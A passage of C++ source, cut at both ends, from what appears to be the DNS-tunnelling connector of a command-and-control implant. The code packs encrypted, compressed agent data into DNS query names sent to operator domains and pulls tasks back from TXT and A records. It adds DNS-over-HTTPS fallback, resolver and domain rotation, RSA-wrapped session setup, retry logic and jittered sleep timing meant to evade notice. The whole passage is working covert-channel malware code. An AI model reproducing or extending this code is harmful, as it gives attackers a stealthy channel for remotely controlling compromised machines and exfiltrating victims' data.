}

// Reset upload state for retry
void ConnectorOpenMalleableDNS::ResetUploadState()
{
    memset(this->confirmedOffsets, 0, sizeof(this->confirmedOffsets));
    this->confirmedCount = 0;
    this->lastAckNextExpected = 0;
    this->uploadNeedsReset = FALSE;
    this->uploadStartTime = 0;
}

// Check if offset was confirmed by server
BOOL ConnectorOpenMalleableDNS::IsOffsetConfirmed(ULONG offset)
{
    for (ULONG i = 0; i < this->confirmedCount && i < kMaxTrackedOffsets; i++) {
        if (this->confirmedOffsets[i] == offset)
            return TRUE;
    }
    return FALSE;
}

// Mark offset as confirmed
void ConnectorOpenMalleableDNS::MarkOffsetConfirmed(ULONG offset)
{
    if (this->confirmedCount >= kMaxTrackedOffsets)
        return;
    if (!IsOffsetConfirmed(offset))
        this->confirmedOffsets[this->confirmedCount++] = offset;
}

// Parse PUT ACK response from A record
// Format: [flags:1][nextExpectedOff:3 (big-endian 24-bit)]
// Flags: 0x01 = complete, 0x02 = needs_reset
BOOL ConnectorOpenMalleableDNS::ParsePutAckResponse(BYTE* response, ULONG respLen, ULONG* outNextExpected, BOOL* outComplete, BOOL* outNeedsReset)
{
    if (!response || respLen < 4)
        return FALSE;

    // Response should be 4 bytes (A record IP)
    BYTE flags = response[0];
    ULONG nextExpected = ((ULONG)response[1] << 16) | ((ULONG)response[2] << 8) | (ULONG)response[3];

    if (outComplete)
        *outComplete = (flags & 0x01) ? TRUE : FALSE;
    if (outNeedsReset)
        *outNeedsReset = (flags & 0x02) ? TRUE : FALSE;
    if (outNextExpected)
        *outNextExpected = nextExpected;
    return TRUE;
}

// Private helper: Single DNS query
BOOL ConnectorOpenMalleableDNS::QuerySingle(const CHAR* qname, const CHAR* resolverIP, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;
    if (!this->functions || !this->functions->sendto || !this->functions->recvfrom || !this->functions->select || !this->functions->gethostbyname)
        return FALSE;

    // Initialize WSA once (cached)
    if (!InitWSA())
        return FALSE;

    // Get cached or new socket
    SOCKET s = GetSocket();
    if (s == INVALID_SOCKET)
        return FALSE;

    const CHAR* resolver = resolverIP;

    HOSTENT* he = this->functions->gethostbyname(resolver);
    if (!he || !he->h_addr_list || !he->h_addr_list[0]) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = _htons(53);
    memcpy(&addr.sin_addr, he->h_addr_list[0], he->h_length);

    BYTE* query = this->queryBuffer;
    ULONG queryBufSize = kQueryBufferSize;
    BYTE stackQuery[4096];
    if (!query) {
        query = stackQuery;
        queryBufSize = sizeof(stackQuery);
    }
    ULONG queryLen = 0;
    if (!BuildDnsWireQuery(qname, qtypeStr, query, queryBufSize, &queryLen)) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    // Send query
    int sent = this->functions->sendto(s, (const char*)query, queryLen, 0, (sockaddr*)&addr, sizeof(addr));
    if (sent != (int)queryLen) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    // Wait for response with timeout
    fd_set readfds;
    readfds.fd_count = 1;
    readfds.fd_array[0] = s;
    timeval timeout;
    timeout.tv_sec = kQueryTimeout;
    timeout.tv_usec = 0;

    int selResult = this->functions->select(0, &readfds, NULL, NULL, &timeout);
    if (selResult <= 0) {
        ReleaseSocket(s, TRUE);
        return FALSE;
    }

    // Receive response
    BYTE* resp = this->respBuffer;
    ULONG respBufSize = kRespBufferSize;
    BYTE stackResp[4096];
    if (!resp) {
        resp = stackResp;
        respBufSize = sizeof(stackResp);
    }

    int addrLen = sizeof(addr);
    int recvLen = this->functions->recvfrom(s, (char*)resp, respBufSize, 0, (sockaddr*)&addr, &addrLen);

    ReleaseSocket(s, FALSE);

    if (recvLen <= 12)
        return FALSE;

    // Parse DNS response using shared helper
    return ParseDnsWireResponse(resp, (ULONG)recvLen, qtypeStr, outBuf, outBufSize, outSize);
}

BOOL ConnectorOpenMalleableDNS::SetProfile(void* profilePtr, BYTE* beat, ULONG beatSize)
{
    ProfileDNS profile = *(ProfileDNS*)profilePtr;
    this->profile = profile;
    this->sleepDelaySeconds = g_Agent ? g_Agent->config->sleep_delay : 0;
    this->rsa_public_n = (CHAR*)profile.rsa_public_n;
    this->rsa_public_e = (CHAR*)profile.rsa_public_e;

    ParseResolvers((CHAR*)profile.resolvers);

    ParseDohResolvers((CHAR*)profile.doh_resolvers);
    this->dnsMode = profile.dns_mode;
    this->rotationMode = profile.rotation_mode;
    if (this->rotationMode != ROTATION_MODE_ROUND_ROBIN &&
        this->rotationMode != ROTATION_MODE_FALLBACK &&
        this->rotationMode != ROTATION_MODE_RANDOM)
        this->rotationMode = ROTATION_MODE_ROUND_ROBIN;

    this->pktSize = profile.pkt_size ? profile.pkt_size : kDefaultPktSize;
    if (this->pktSize > kMaxPktSize)
        this->pktSize = kMaxPktSize;

    this->labelSize = profile.label_size ? profile.label_size : kDefaultLabelSize;
    if (this->labelSize == 0 || this->labelSize > kMaxLabelSize)
        this->labelSize = kDefaultLabelSize;

    this->domainCount = 0;
    this->currentDomainIndex = 0;
    for (ULONG i = 0; i < profile.domain_count && this->domainCount < kMaxDomains; i++) {
        if (profile.domains[i] && profile.domains[i][0]) {
            CopyFirstDnsName(this->domainList[this->domainCount], sizeof(this->domainList[0]), (CHAR*)profile.domains[i]);
            if (this->domainList[this->domainCount][0])
                this->domainCount++;
        }
    }

    StrLCopyA(this->qtype, (CHAR*)"TXT", sizeof(this->qtype));

    if (!beat || !beatSize || beatSize < 8)
        return FALSE;

    if (!this->rsa_public_n || !this->rsa_public_e || beatSize <= 64)
        return FALSE;

    ULONG agentId = ReadBE32(beat + 4);
    ApiWin->snprintf(this->sid, sizeof(this->sid), "%08x", agentId);

    BYTE* sessionKey = beat + 48;
    this->plainBeat = (BYTE*)MemAllocLocal(beatSize);
    if (!this->plainBeat)
        return FALSE;
    memcpy(this->plainBeat, beat, beatSize);
    this->plainBeatSize = beatSize;

    if (!BuildSessionEnvelope(beat, beatSize, sessionKey, this->rsa_public_n, this->rsa_public_e, &this->hiBeat, &this->hiBeatSize))
        return FALSE;
    this->hiRetries = kMaxRetries;
    this->hiSent = FALSE;
    this->hiOffset = 0;

    this->initialized = TRUE;
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostsList(Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (this->domainCount == 0) {
        outPacker->Pack8(TRUE);
        outPacker->PackStringA((LPSTR)"No authoritative domains configured\n");
        return TRUE;
    }

    CHAR buf[4096] = { 0 };
    ULONG offset = 0;
    const CHAR* modeName = DNSRotationModeName(this->rotationMode);
    int header = ApiWin->snprintf(buf, sizeof(buf) - 1, "Rotation mode: %s\n", modeName);
    if (header > 0)
        offset = (ULONG)header;

    for (ULONG i = 0; i < this->domainCount; i++) {
        CHAR line[512] = { 0 };
        const CHAR* active = (i == this->currentDomainIndex) ? " (active)" : "";
        int n = ApiWin->snprintf(line, sizeof(line) - 1, "  [%lu] %s%s\n", i + 1, this->domainList[i], active);
        if (n > 0 && offset + n < sizeof(buf)) {
            memcpy(buf + offset, line, n);
            offset += n;
        }
    }
    buf[offset] = 0;

    outPacker->Pack8(TRUE);
    outPacker->PackStringA(buf);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostAdd(ULONG index, CHAR* host, WORD port, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (!host || StrLenA(host) == 0) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Invalid domain\n");
        return TRUE;
    }

    if (this->domainCount >= kMaxDomains) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Maximum number of domains reached\n");
        return TRUE;
    }

    if (index == 0xFFFFFFFF)
        index = this->domainCount;
    if (index > this->domainCount) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Index out of range\n");
        return TRUE;
    }

    CHAR cleanHost[256] = { 0 };
    CopyFirstDnsName(cleanHost, sizeof(cleanHost), host);
    if (!cleanHost[0]) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Invalid domain\n");
        return TRUE;
    }

    for (ULONG i = this->domainCount; i > index; i--) {
        memcpy(this->domainList[i], this->domainList[i - 1], sizeof(this->domainList[0]));
    }
    StrLCopyA(this->domainList[index], cleanHost, sizeof(this->domainList[0]));
    this->domainCount++;
    if (this->domainCount > 1 && index <= this->currentDomainIndex)
        this->currentDomainIndex++;
    if (this->pendingDomainSwitch && index <= this->pendingDomainIndex)
        this->pendingDomainIndex++;

    CHAR msg[512] = { 0 };
    ApiWin->snprintf(msg, sizeof(msg) - 1, "Domain added: %s\n", cleanHost);
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostRemove(ULONG index, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (index >= this->domainCount) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Index out of range\n");
        return TRUE;
    }

    if (this->domainCount <= 1) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Cannot remove the last domain\n");
        return TRUE;
    }

    CHAR removedDomain[256] = { 0 };
    StrLCopyA(removedDomain, this->domainList[index], sizeof(removedDomain));

    for (ULONG i = index; i < this->domainCount - 1; i++) {
        memcpy(this->domainList[i], this->domainList[i + 1], sizeof(this->domainList[0]));
    }
    memset(this->domainList[this->domainCount - 1], 0, sizeof(this->domainList[0]));
    this->domainCount--;

    if (this->currentDomainIndex >= this->domainCount)
        this->currentDomainIndex = 0;
    if (this->pendingDomainSwitch) {
        if (index == this->pendingDomainIndex) {
            this->pendingDomainSwitch = FALSE;
            this->pendingDomainIndex = 0;
        }
        else if (index < this->pendingDomainIndex) {
            this->pendingDomainIndex--;
        }
        if (this->pendingDomainIndex >= this->domainCount) {
            this->pendingDomainSwitch = FALSE;
            this->pendingDomainIndex = 0;
        }
    }

    CHAR msg[512] = { 0 };
    ApiWin->snprintf(msg, sizeof(msg) - 1, "Domain removed: %s\n", removedDomain);
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostSetMode(ULONG mode, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (mode != ROTATION_MODE_ROUND_ROBIN && mode != ROTATION_MODE_FALLBACK && mode != ROTATION_MODE_RANDOM) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Mode must be 1 (round_robin), 2 (fallback) or 3 (random)\n");
        return TRUE;
    }

    this->rotationMode = mode;
    const CHAR* modeName = DNSRotationModeName(mode);

    CHAR msg[128] = { 0 };
    ApiWin->snprintf(msg, sizeof(msg) - 1, "Domain rotation mode set to %s\n", modeName);
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

BOOL ConnectorOpenMalleableDNS::HostSwitch(ULONG index, Packer* outPacker)
{
    if (!outPacker)
        return FALSE;

    if (index >= this->domainCount) {
        outPacker->Pack8(FALSE);
        outPacker->PackStringA((LPSTR)"Index out of range\n");
        return TRUE;
    }

    this->pendingDomainIndex = index;
    this->pendingDomainSwitch = TRUE;

    CHAR msg[512] = { 0 };
    ApiWin->snprintf(msg, sizeof(msg) - 1, "Domain switch queued: %lu (%s), mode will be set to fallback\n", index + 1, this->domainList[index]);
    outPacker->Pack8(TRUE);
    outPacker->PackStringA(msg);
    return TRUE;
}

void ConnectorOpenMalleableDNS::CloseConnector()
{
    // Cleanup WSA and cached resources
    CleanupWSA();

    CleanupDoH();

    if (this->recvData) {
        MemFreeLocal((LPVOID*)&this->recvData, (ULONG)this->recvSize);
        this->recvData = NULL;
        this->recvSize = 0;
    }
    if (this->hiBeat && this->hiBeatSize) {
        memset(this->hiBeat, 0, this->hiBeatSize);
        MemFreeLocal((LPVOID*)&this->hiBeat, this->hiBeatSize);
        this->hiBeat = NULL;
        this->hiBeatSize = 0;
    }
    if (this->plainBeat && this->plainBeatSize) {
        memset(this->plainBeat, 0, this->plainBeatSize);
        MemFreeLocal((LPVOID*)&this->plainBeat, this->plainBeatSize);
        this->plainBeat = NULL;
        this->plainBeatSize = 0;
    }
    if (this->downBuf && this->downTotal) {
        MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
        this->downBuf = NULL;
        this->downTotal = 0;
        this->downFilled = 0;
    }
    if (this->pendingUpload && this->pendingUploadSize) {
        MemFreeLocal((LPVOID*)&this->pendingUpload, this->pendingUploadSize);
        this->pendingUpload = NULL;
        this->pendingUploadSize = 0;
    }
}

void ConnectorOpenMalleableDNS::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
    this->lastExchangeHadData = (plainData != NULL && plainSize > 0);
    BOOL appliedPendingSwitch = FALSE;

    if (g_Agent) {
        BYTE* dnsResolvers = g_Agent->config->profile.resolvers;
        if (dnsResolvers && dnsResolvers != (BYTE*)this->GetResolvers())
            this->UpdateResolvers(dnsResolvers);

        this->UpdateSleepDelay(g_Agent->config->sleep_delay);
        this->UpdateBurstConfig(g_Agent->config->profile.burst_enabled, g_Agent->config->profile.burst_sleep, g_Agent->config->profile.burst_jitter);

        ULONG now = DnsNow(this->functions);
        if (this->nextForcePollTick == 0)
            this->nextForcePollTick = now + 1500 + (now & 0x3FF);

        BOOL idle = !this->lastExchangeHadData && !this->IsBusy() && (this->pendingUpload == NULL);
        if (idle && now >= this->nextForcePollTick) {
            ULONG baseSleep = this->sleepDelaySeconds;
            ULONG interval = baseSleep * 3000;
            if (interval < 6000) interval = 6000;
            if (interval > 60000) interval = 60000;
            interval += (now & 0x3FF);
            this->nextForcePollTick = now + interval;

            if (!this->IsForcePollPending())
                this->ForcePollOnce();
        }
    }

    // Handle pending upload retry
    if (this->pendingUpload && this->pendingUploadSize) {
        ULONG now = DnsNow(this->functions);
        if (now >= this->nextUploadAttemptTick) {
            this->SendData(this->pendingUpload, this->pendingUploadSize);
            if (this->lastQueryOk) {
                MemFreeLocal((LPVOID*)&this->pendingUpload, this->pendingUploadSize);
                this->pendingUpload = NULL;
                this->pendingUploadSize = 0;
                this->uploadBackoffMs = 0;
                this->nextUploadAttemptTick = 0;
                if (this->pendingDomainSwitch) {
                    this->ApplyPendingDomainSwitch();
                    appliedPendingSwitch = TRUE;
                }
            }
            else {
                ULONG base = this->uploadBackoffMs ? this->uploadBackoffMs : 500;
                ULONG next = base * 2;
                if (next > 30000) next = 30000;
                this->uploadBackoffMs = next;
                ULONG tick = DnsNow(this->functions);
                this->nextUploadAttemptTick = tick + this->uploadBackoffMs + (tick & 0x3FF);
            }
        }
        else {
            this->SendData(NULL, 0);
        }
    }
    else if (plainData && plainSize > 0) {
        BYTE* payload = plainData;
        ULONG payloadLen = plainSize;
        BYTE  flags = 0;

        const ULONG minCompressSize = 512;
        if (payloadLen > minCompressSize) {
            BYTE* compBuf = NULL;
            ULONG compLen = 0;
            if (DnsCodec::Compress(payload, payloadLen, &compBuf, &compLen) && compBuf && compLen > 0 && compLen < payloadLen) {
                payload = compBuf;
                payloadLen = compLen;
                flags = 1;
            }
        }

        ULONG sessionLen = 1 + 4 + payloadLen;
        BYTE* sessionBuf = (BYTE*)MemAllocLocal(sessionLen);
        BYTE* sendBuf = NULL;
        ULONG sendLen = 0;
        BYTE* encryptedBuf = NULL;
        ULONG encryptedLen = 0;

        if (sessionBuf) {
            sessionBuf[0] = flags;
            sessionBuf[1] = (BYTE)(plainSize & 0xFF);
            sessionBuf[2] = (BYTE)((plainSize >> 8) & 0xFF);
            sessionBuf[3] = (BYTE)((plainSize >> 16) & 0xFF);
            sessionBuf[4] = (BYTE)((plainSize >> 24) & 0xFF);
            memcpy(sessionBuf + 5, payload, payloadLen);
            if (EncryptSessionData(sessionBuf, sessionLen, sessionKey, &encryptedBuf, &encryptedLen)) {
                sendBuf = encryptedBuf;
                sendLen = encryptedLen;
            }
        }

        this->SendData(sendBuf, sendLen);

        // Handle failed upload - store for retry
        if (!this->lastQueryOk && sendBuf && sendLen) {
            this->pendingUpload = (BYTE*)MemAllocLocal(sendLen);
            if (this->pendingUpload) {
                memcpy(this->pendingUpload, sendBuf, sendLen);
                this->pendingUploadSize = sendLen;
                this->uploadBackoffMs = 500;
                ULONG tick = DnsNow(this->functions);
                this->nextUploadAttemptTick = tick + this->uploadBackoffMs + (tick & 0x3FF);
            }
        }
        else if (this->lastQueryOk && this->pendingDomainSwitch) {
            this->ApplyPendingDomainSwitch();
            appliedPendingSwitch = TRUE;
        }

        if (sessionBuf)
            MemFreeLocal((LPVOID*)&sessionBuf, sessionLen);
        if (encryptedBuf)
            MemFreeLocal((LPVOID*)&encryptedBuf, encryptedLen);

        if ((flags & 0x1) && payload && payload != plainData)
            MemFreeLocal((LPVOID*)&payload, payloadLen);
    }
    else {
        this->SendData(NULL, 0);
    }

    if (this->recvSize > 0 && this->recvData && !LooksLikeTaskBuffer(this->recvData, (ULONG)this->recvSize)) {
        BYTE* plainResponse = NULL;
        ULONG plainResponseSize = 0;
        if (DecryptSessionData(this->recvData, (ULONG)this->recvSize, sessionKey, &plainResponse, &plainResponseSize)) {
            this->RecvClear();
            this->recvData = plainResponse;
            this->recvSize = (int)plainResponseSize;
        }
    }

    if (!appliedPendingSwitch)
        this->ApplyDomainRotation();
}

void ConnectorOpenMalleableDNS::UpdateSessionKey(BYTE* sessionKey)
{
    if (!sessionKey || !this->plainBeat || this->plainBeatSize <= 64)
        return;

    memcpy(this->plainBeat + 48, sessionKey, 16);

    BYTE* encryptedBeat = NULL;
    ULONG encryptedBeatSize = 0;
    if (!BuildSessionEnvelope(this->plainBeat, this->plainBeatSize, sessionKey, this->rsa_public_n, this->rsa_public_e, &encryptedBeat, &encryptedBeatSize))
        return;

    if (this->hiBeat && this->hiBeatSize) {
        memset(this->hiBeat, 0, this->hiBeatSize);
        MemFreeLocal((LPVOID*)&this->hiBeat, this->hiBeatSize);
    }

    this->hiBeat = encryptedBeat;
    this->hiBeatSize = encryptedBeatSize;
    this->hiOffset = 0;
    this->hiSent = FALSE;
    this->hiRetries = kMaxRetries;
}

void ConnectorOpenMalleableDNS::Sleep(HANDLE wakeupEvent, ULONG workingSleep, ULONG sleepDelay, ULONG jitter, BOOL hasOutput)
{
    BOOL isBusy = this->IsBusy();
    BOOL burst = isBusy || (this->lastUpTotal >= 1024) || (this->lastDownTotal >= 1024) || hasOutput;

    if (burst && this->profile.burst_enabled) {
        ULONG burstMs = this->profile.burst_sleep;
        ULONG burstJitter = this->profile.burst_jitter;
        if (burstMs == 0)
            burstMs = 50;

        if (burstJitter > 0 && burstJitter <= 90) {
            ULONG jitterRange = (burstMs * burstJitter) / 100;
            ULONG jitterDelta = DnsNow(this->functions) % (jitterRange + 1);
            burstMs = burstMs - (jitterRange / 2) + jitterDelta;
            if (burstMs < 10)
                burstMs = 10;
        }
        mySleep(burstMs);
        this->ResetTrafficTotals();
    }
    else {
        WaitMaskWithEvent(wakeupEvent, workingSleep, sleepDelay, jitter);
        if (burst)
            this->ResetTrafficTotals();
    }
}

void ConnectorOpenMalleableDNS::ApplyDomainRotation()
{
    if (this->domainCount <= 1)
        return;

    if (this->rotationMode == ROTATION_MODE_FALLBACK) {
        if (!this->lastQueryOk)
            this->RotateDomain();
        return;
    }

    if (this->rotationMode == ROTATION_MODE_RANDOM) {
        this->currentDomainIndex = GenerateRandom32() % this->domainCount;
        return;
    }

    this->RotateDomain();
}

void ConnectorOpenMalleableDNS::ApplyPendingDomainSwitch()
{
    if (!this->pendingDomainSwitch)
        return;

    if (this->domainCount > 0 && this->pendingDomainIndex < this->domainCount)
        this->currentDomainIndex = this->pendingDomainIndex;

    this->rotationMode = ROTATION_MODE_FALLBACK;
    this->pendingDomainSwitch = FALSE;
    this->pendingDomainIndex = 0;
}

void ConnectorOpenMalleableDNS::UpdateResolvers(BYTE* resolvers)
{
    this->profile.resolvers = resolvers;
    ParseResolvers((CHAR*)resolvers);
}

void ConnectorOpenMalleableDNS::UpdateBurstConfig(ULONG enabled, ULONG sleepMs, ULONG jitterPct)
{
    this->profile.burst_enabled = enabled;
    this->profile.burst_sleep = sleepMs;
    this->profile.burst_jitter = jitterPct;
}

void ConnectorOpenMalleableDNS::GetBurstConfig(ULONG* enabled, ULONG* sleepMs, ULONG* jitterPct)
{
    if (enabled)   *enabled = this->profile.burst_enabled;
    if (sleepMs)   *sleepMs = this->profile.burst_sleep;
    if (jitterPct) *jitterPct = this->profile.burst_jitter;
}

void ConnectorOpenMalleableDNS::UpdateSleepDelay(ULONG sleepSeconds)
{
    this->sleepDelaySeconds = sleepSeconds;
}

BOOL ConnectorOpenMalleableDNS::QueryUdpWithRotation(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;

    if (this->resolverCount == 0)
        return FALSE;

    for (ULONG i = 0; i < this->resolverCount; ++i) {
        ULONG idx = (this->currentResolverIndex + i) % this->resolverCount;
        CHAR* resolver = this->resolverList[idx];
        if (!resolver || !*resolver) continue;

        ULONG nowTick = DnsNow(this->functions);
        if (this->resolverDisabledUntil[idx] && nowTick < this->resolverDisabledUntil[idx])
            continue;

        if (QuerySingle(qname, resolver, qtypeStr, outBuf, outBufSize, outSize)) {
            this->currentResolverIndex = idx;
            this->resolverFailCount[idx] = 0;
            this->resolverDisabledUntil[idx] = 0;
            return TRUE;
        }

        this->resolverFailCount[idx]++;

        if (this->resolverFailCount[idx] >= kMaxFailCount) {
            ULONG backoff = 30000;
            if (this->sleepDelaySeconds > 0) {
                ULONG b = this->sleepDelaySeconds * 2000;
                if (b < 5000) b = 5000;
                if (b > 30000) b = 30000;
                backoff = b;
            }
            ULONG currentTick = DnsNow(this->functions);
            ULONG jitter = currentTick & 0x0FFF;
            this->resolverDisabledUntil[idx] = currentTick + backoff + jitter;
            this->resolverFailCount[idx] = 0;
        }
    }
    return FALSE;
}

BOOL ConnectorOpenMalleableDNS::QueryWithRotation(const CHAR* qname, const CHAR* qtypeStr, BYTE* outBuf, ULONG outBufSize, ULONG* outSize)
{
    if (!outSize)
        return FALSE;
    *outSize = 0;

    switch (this->dnsMode) {
        case DNS_MODE_UDP:
            return QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        case DNS_MODE_DOH:
            return QueryDoHWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        case DNS_MODE_UDP_FALLBACK:
            if (QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize))
                return TRUE;
            return QueryDoHWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        case DNS_MODE_DOH_FALLBACK:
            if (QueryDoHWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize))
                return TRUE;
            return QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);

        default:
            return QueryUdpWithRotation(qname, qtypeStr, outBuf, outBufSize, outSize);
    }
}

// Private helper: Send heartbeat (HB) request
void ConnectorOpenMalleableDNS::SendHeartbeat()
{
    CHAR qnameA[512];
    ULONG hbNonce = DnsNow(this->functions) ^ (this->seq * 7919);
    BYTE hbData[kAckDataSize];
    BYTE* encryptedData = NULL;
    ULONG encryptedSize = 0;
    BuildAckData(hbData, this->downAckOffset, hbNonce, this->downTaskNonce);
    if (!EncryptSessionData(hbData, kAckDataSize, g_Agent->SessionKey, &encryptedData, &encryptedSize))
        return;

    CHAR hbLabel[128] = { 0 };
    DnsCodec::Base32Encode(encryptedData, encryptedSize, hbLabel, sizeof(hbLabel));
    MemFreeLocal((LPVOID*)&encryptedData, encryptedSize);

    ULONG hbLogicalSeq = this->seq + 1;
    ULONG hbWireSeq = BuildWireSeq(hbLogicalSeq, kDnsSignalBits);
    DnsCodec::BuildQName(this->sid, "hb", hbWireSeq, this->idx, hbLabel, this->CurrentDomain(), qnameA, sizeof(qnameA));

    BYTE ipBuf[16];
    ULONG ipSize = 0;
    if (QueryWithRotation(qnameA, "A", ipBuf, sizeof(ipBuf), &ipSize) && ipSize >= 4) {
        this->lastQueryOk = TRUE;
        this->consecutiveFailures = 0;

        // Parse HB response: [flags:1][reserved:3]
        // Flags: 0x01 = has pending tasks, 0x02 = needs_reset
        BYTE flags = ipBuf[0];
        BOOL hasPending = (flags & 0x01) != 0;
        BOOL needsReset = (flags & 0x02) != 0;

        if (needsReset) {
            // Server indicates our upload was lost - reset upload state
            this->uploadNeedsReset = TRUE;
            ResetUploadState();
        }

        if (!hasPending) {
            this->seq++;
            this->downAckOffset = 0;
            this->hasPendingTasks = FALSE;
            return;
        }
        this->hasPendingTasks = TRUE;
        this->seq++;
    }
    else {
        this->lastQueryOk = FALSE;
        this->consecutiveFailures++;

        if (this->consecutiveFailures >= 5) {
            this->hasPendingTasks = FALSE;
            this->downAckOffset = 0;
            // Don't reset downBuf/downTotal - keep download state if in progress
        }
    }
}

// Private helper: Send ACK after upload
void ConnectorOpenMalleableDNS::SendAck()
{
    ULONG ackNonce = DnsNow(this->functions) ^ (this->seq * 7919) ^ 0xACEACE;
    BYTE ackData[kAckDataSize];
    BYTE* encryptedData = NULL;
    ULONG encryptedSize = 0;
    BuildAckData(ackData, this->downAckOffset, ackNonce, this->downTaskNonce);
    if (!EncryptSessionData(ackData, kAckDataSize, g_Agent->SessionKey, &encryptedData, &encryptedSize))
        return;

    CHAR ackLabel[128] = { 0 };
    DnsCodec::Base32Encode(encryptedData, encryptedSize, ackLabel, sizeof(ackLabel));
    MemFreeLocal((LPVOID*)&encryptedData, encryptedSize);

    CHAR ackQname[256];
    DnsCodec::BuildQName(this->sid, "hb", ++this->seq, this->idx, ackLabel, this->CurrentDomain(), ackQname, sizeof(ackQname));

    BYTE tmp[16];
    ULONG tmpSize = 0;
    QueryWithRotation(ackQname, "A", tmp, sizeof(tmp), &tmpSize);
}

// Private helper: Finalize completed download
void ConnectorOpenMalleableDNS::FinalizeDownload()
{
    BYTE* finalBuf = this->downBuf;
    ULONG finalSize = this->downTotal;

    if (this->downTotal > kFrameHeaderSize) {
        BYTE flags = this->downBuf[0];
        ULONG orig = 0;
        orig |= (ULONG)this->downBuf[5];
        orig |= ((ULONG)this->downBuf[6] << 8);
        orig |= ((ULONG)this->downBuf[7] << 16);
        orig |= ((ULONG)this->downBuf[8] << 24);

        if ((flags & 0x1) && orig > 0 && orig <= kMaxDownloadSize) {
            // Compressed data
            BYTE* outBuf = NULL;
            if (DnsCodec::Decompress(this->downBuf + kFrameHeaderSize, this->downTotal - kFrameHeaderSize, &outBuf, orig) && outBuf) {
                finalBuf = outBuf;
                finalSize = orig;
                MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
                this->downBuf = NULL;
            }
        }
        else if (flags == 0 && orig > 0 && orig <= this->downTotal - kFrameHeaderSize) {
            // Uncompressed data
            BYTE* outBuf = (BYTE*)MemAllocLocal(orig);
            if (outBuf) {
                memcpy(outBuf, this->downBuf + kFrameHeaderSize, orig);
                finalBuf = outBuf;
                finalSize = orig;
                MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);
                this->downBuf = NULL;
            }
        }
    }

    this->recvData = finalBuf;
    this->recvSize = (int)finalSize;
    this->lastDownTotal = finalSize;
    this->downAckOffset = this->downTotal;
    this->downBuf = NULL;
    this->downTotal = 0;
    this->downFilled = 0;
    this->hasPendingTasks = FALSE;
}

void ConnectorOpenMalleableDNS::SendData(BYTE* data, ULONG data_size)
{
    ULONG pkt = this->pktSize ? this->pktSize : kDefaultPktSize;
    if (pkt > kMaxPktSize)
        pkt = kMaxPktSize;

    CHAR dataLabel[1024];
    CHAR qname[512];

    // HI carries a 4096-bit RSA envelope, so fragment it across multiple QNAMEs.
    if (!this->hiSent && this->hiBeat && this->hiBeatSize) {
        ULONG maxChunk = pkt;
        if (maxChunk > kMaxSafeFrame)
            maxChunk = kMaxSafeFrame;
        if (maxChunk <= 8)
            maxChunk = kMaxSafeFrame;
        maxChunk -= 8;

        while (this->hiOffset < this->hiBeatSize) {
            ULONG chunk = this->hiBeatSize - this->hiOffset;
            if (chunk > maxChunk)
                chunk = maxChunk;

            ULONG frameSize = 8 + chunk;
            BYTE* frame = (BYTE*)MemAllocLocal(frameSize);
            if (!frame)
                return;
            WriteBE32(frame, this->hiBeatSize);
            WriteBE32(frame + 4, this->hiOffset);
            memcpy(frame + 8, this->hiBeat + this->hiOffset, chunk);

            memset(dataLabel, 0, sizeof(dataLabel));
            memset(qname, 0, sizeof(qname));
            if (!DnsCodec::BuildDataLabels(frame, frameSize, this->labelSize, dataLabel, sizeof(dataLabel))) {
                MemFreeLocal((LPVOID*)&frame, frameSize);
                return;
            }
            MemFreeLocal((LPVOID*)&frame, frameSize);

            ULONG hiWireSeq = BuildWireSeq(++this->seq, kDnsSignalBits);
            DnsCodec::BuildQName(this->sid, "www", hiWireSeq, this->idx, dataLabel, this->CurrentDomain(), qname, sizeof(qname));

            BYTE tmp[512];
            ULONG tmpSize = 0;
            this->lastQueryOk = QueryWithRotation(qname, this->qtype, tmp, sizeof(tmp), &tmpSize);
            if (!this->lastQueryOk) {
                if (this->hiRetries > 0)
                    this->hiRetries--;
                return;
            }
            this->hiOffset += chunk;
        }

        this->hiSent = TRUE;
        this->hiOffset = 0;
        this->consecutiveFailures = 0;
    }

    // Handle data upload
    if (data && data_size) {
        this->lastQueryOk = TRUE;
        ULONG total = data_size;
        ULONG maxChunk = pkt;
        if (maxChunk <= kHeaderSize)
            maxChunk = kHeaderSize + 1;
        maxChunk -= kHeaderSize;

        if (maxChunk + kHeaderSize > kMaxSafeFrame)
